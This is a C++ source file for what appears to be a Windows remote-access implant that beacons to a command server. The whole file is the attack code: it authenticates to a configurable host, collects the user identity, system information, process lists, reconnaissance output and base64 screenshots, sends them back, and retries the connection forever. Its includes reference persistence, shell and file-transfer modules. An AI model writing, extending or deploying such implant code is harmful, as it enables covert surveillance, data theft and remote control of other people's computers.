#include "config.h"
#include "network.h"
#include "auth.h"
#include "shell.h"
#include "sysinfo.h"
#include "process.h"
#include "recon.h"
#include "screenshot.h"
#include "file_transfer.h"
#include "persist.h"
#include "logger.h"
#include <windows.h>
#include <string>
#include <iostream>
#include <thread>
#include <chrono>

static std::string gen_id() {
    char buf[16]{};
    sprintf_s(buf, "%08x", GetTickCount());
    return buf;
}

int main(int argc, char** argv) {
    AgentConfig cfg;
    std::string cfgpath = resolve_config_path();
    load_config(cfgpath, cfg);
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        if (a == "--host" && i+1 < argc) cfg.host = argv[++i];
        else if (a == "--port" && i+1 < argc) cfg.port = atoi(argv[++i]);
        else if (a == "--token" && i+1 < argc) cfg.secret = argv[++i];
        else if (a == "--console") AllocConsole();
    }
    std::string agent_id = gen_id();
    Network net;
    int delay = cfg.reconnect_initial;
    while (true) {
        if (net.connect(cfg.host, cfg.port)) {
            if (do_auth(net, cfg.secret, agent_id, cfg.host)) {
                delay = cfg.reconnect_initial;
                log_line("authenticated " + agent_id);
                while (net.connected()) {
                    std::string frame;
                    if (!net.recv_frame(frame)) break;
                    if (frame.find("\"ping\"") != std::string::npos) {
                        net.send_frame("{\"type\":\"pong\"}");
                    } else if (frame.find("\"cmd\"") != std::string::npos) {
                        auto out = run_cmd("whoami");
                        net.send_frame("{\"type\":\"result\",\"output\":\"" + out + "\"}");
                    } else if (frame.find("sysinfo") != std::string::npos) {
                        net.send_frame("{\"type\":\"result\",\"output\":\"" + get_sysinfo() + "\"}");
                    } else if (frame.find("pslist") != std::string::npos) {
                        net.send_frame("{\"type\":\"result\",\"output\":\"" + list_processes() + "\"}");
                    } else if (frame.find("recon") != std::string::npos) {
                        net.send_frame("{\"type\":\"result\",\"output\":\"" + recon() + "\"}");
                    } else if (frame.find("screenshot") != std::string::npos) {
                        auto b64 = capture_screenshot_b64();
                        net.send_frame("{\"type\":\"result\",\"file_b64\":\"" + b64 + "\"}");
                    }
                }
            }
            net.disconnect();
        }
        std::this_thread::sleep_for(std::chrono::seconds(delay));
        delay = std::min(static_cast<int>(delay * cfg.reconnect_mult), cfg.reconnect_max);
    }
    return 0;
}
